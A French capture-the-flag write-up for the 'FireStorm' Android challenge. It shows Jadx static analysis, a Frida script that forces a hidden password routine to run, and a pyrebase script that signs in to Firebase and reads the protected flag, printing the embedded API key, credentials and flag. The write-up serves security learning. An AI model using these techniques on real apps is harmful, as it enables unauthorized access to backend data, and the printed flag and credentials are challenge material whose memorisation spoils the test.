# Rapport de Challenge : FireStorm - Reverse Android et Instrumentation Dynamique

## Description du Challenge

Le challenge **FireStorm** consiste à récupérer un flag stocké dans une base de données Firebase protégée. L'application Android fournie contient la logique nécessaire pour générer un mot de passe d'authentification, mais cette logique n'est jamais exécutée durant l'utilisation normale de l'application. L'objectif est d'utiliser l'instrumentation dynamique pour forcer l'exécution de cette routine et obtenir les informations d'identification.

* **Niveau** : Moyen
* **Concepts clés** : Analyse statique, Reverse Engineering natif, Hooking Java (Frida), Firebase Authentication.

---

## 1. Analyse Statique

L'analyse de l'APK via **Jadx-GUI** a permis d'identifier les composants critiques au sein du package `com.pwnsec.firestorm`.

### Identification de la méthode cible

Dans la classe `MainActivity`, une méthode nommée `Password()` est présente. Son rôle est de construire le mot de passe final en concaténant des chaînes de caractères statiques (extraites de `strings.xml`) et une valeur dynamique générée par une fonction native :

```java
public String Password() {
    String s1 = getString(R.string.s1);
    String s2 = getString(R.string.s2);
    // ...
    String randomPart = generateRandomStrings(...); // Fonction native dans libfirestorm.so
    String finalPassword = s1 + s2 + randomPart + ... ;
    return finalPassword;
}

```

### Configuration Firebase

L'examen du fichier `res/values/strings.xml` a révélé les paramètres de configuration nécessaires pour interagir avec l'instance Firebase :

* **API Key** : `AIzaSyAXsK0qsx4RuLSA9C8IPSWd0eQ67HVHuJY`
* **Firebase Email** : `TK757567@pwnsec.xyz`
* **Database URL** : `https://firestorm-9d3db-default-rtdb.firebaseio.com`

---

## 2. Instrumentation Dynamique avec Frida

La méthode `Password()` n'étant jamais appelée par le flux d'exécution de l'application, il est nécessaire d'instancier la classe ou de récupérer une instance existante en mémoire pour invoquer la fonction manuellement.

### Script de Hooking (`frida_firestorm.js`)

Le script suivant utilise `Java.choose` pour localiser l'instance active de `MainActivity` dans le tas (heap) de la machine virtuelle Dalvik/ART et exécuter la méthode.

```javascript
Java.perform(function() {
    function getPassword() {
        console.log("[*] Recherche d'instances de MainActivity...");

        Java.choose('com.pwnsec.firestorm.MainActivity', {
            onMatch: function(instance) {
                console.log("[+] Instance trouvée : " + instance);
                try {
                    var pass = instance.Password();
                    console.log("[+] Mot de passe Firebase généré : " + pass);
                } catch (e) {
                    console.log("[-] Erreur : " + e);
                }
            },
            onComplete: function() {
                console.log("[*] Recherche terminée.");
            }
        });
    }

    // Délai de 3 secondes pour permettre le chargement de la bibliothèque native
    setTimeout(getPassword, 3000);
});

```

### Exécution

La commande suivante lance l'application et injecte le script :

```bash
frida -U -f com.pwnsec.firestorm -l frida_firestorm.js --no-pause

```

Le mot de passe dynamique récupéré lors de l'exécution est : `C7_dotpsC7l7f__In_i.IdtIpaufoaIIDIdnndIfC`

---

## 3. Extraction du Flag (Firebase)

Une fois le mot de passe obtenu, un script Python utilisant la bibliothèque `pyrebase4` est employé pour s'authentifier et lire les données protégées.

### Script d'exploitation (`get_flag.py`)

```python
import pyrebase

config = {
    "apiKey": "AIzaSyAXsK0qsx4RuLSA9C8IPSWd0eQ67HVHuJY",
    "authDomain": "firestorm-9d3db.firebaseapp.com",
    "databaseURL": "https://firestorm-9d3db-default-rtdb.firebaseio.com",
    "storageBucket": "firestorm-9d3db.appspot.com",
    "projectId": "firestorm-9d3db"
}

firebase = pyrebase.initialize_app(config)
auth = firebase.auth()

email = "TK757567@pwnsec.xyz"
password = "C7_dotpsC7l7f__In_i.IdtIpaufoaIIDIdnndIfC"

try:
    user = auth.sign_in_with_email_and_password(email, password)
    db = firebase.database()
    flag_data = db.get(user['idToken'])
    print("FLAG récupéré : " + str(flag_data.val()))
except Exception as e:
    print("Erreur d'authentification : " + str(e))

```

---

## 4. Conclusion

Le challenge démontre l'inefficacité de l'obscurité par le code "mort" ou inactif. L'utilisation combinée de l'analyse statique pour comprendre la structure et de l'instrumentation dynamique pour manipuler l'état d'exécution permet de contourner les protections basées sur la génération de secrets côté client.

**Flag final** :
`PWNSEC{C0ngr4ts_Th4t_w45_4N_345y_P4$$w0rd_t0_G3t!!!0R!5_!t???}`
